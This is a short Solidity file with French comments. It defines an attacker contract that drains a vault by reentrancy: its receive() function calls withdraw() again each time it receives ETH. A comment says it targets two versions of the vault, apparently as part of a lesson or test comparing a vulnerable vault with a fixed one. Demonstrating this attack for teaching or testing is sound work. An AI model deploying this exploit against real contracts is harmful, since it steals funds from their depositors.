// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IVault {
    function deposit() external payable;
    function withdraw() external;
}

/// @notice Attaque les deux versions du coffre, car elles ont la meme interface.
contract AttaqueReentrance {
    IVault public immutable vault;
    uint256 private mise;

    constructor(address v) {
        vault = IVault(v);
    }

    function attaquer() external payable {
        mise = msg.value;
        vault.deposit{value: msg.value}();
        vault.withdraw();
    }

    /// Executee a chaque reception d'ETH : c'est ici qu'on rappelle le coffre.
    receive() external payable {
        if (address(vault).balance >= mise) vault.withdraw();
    }
}
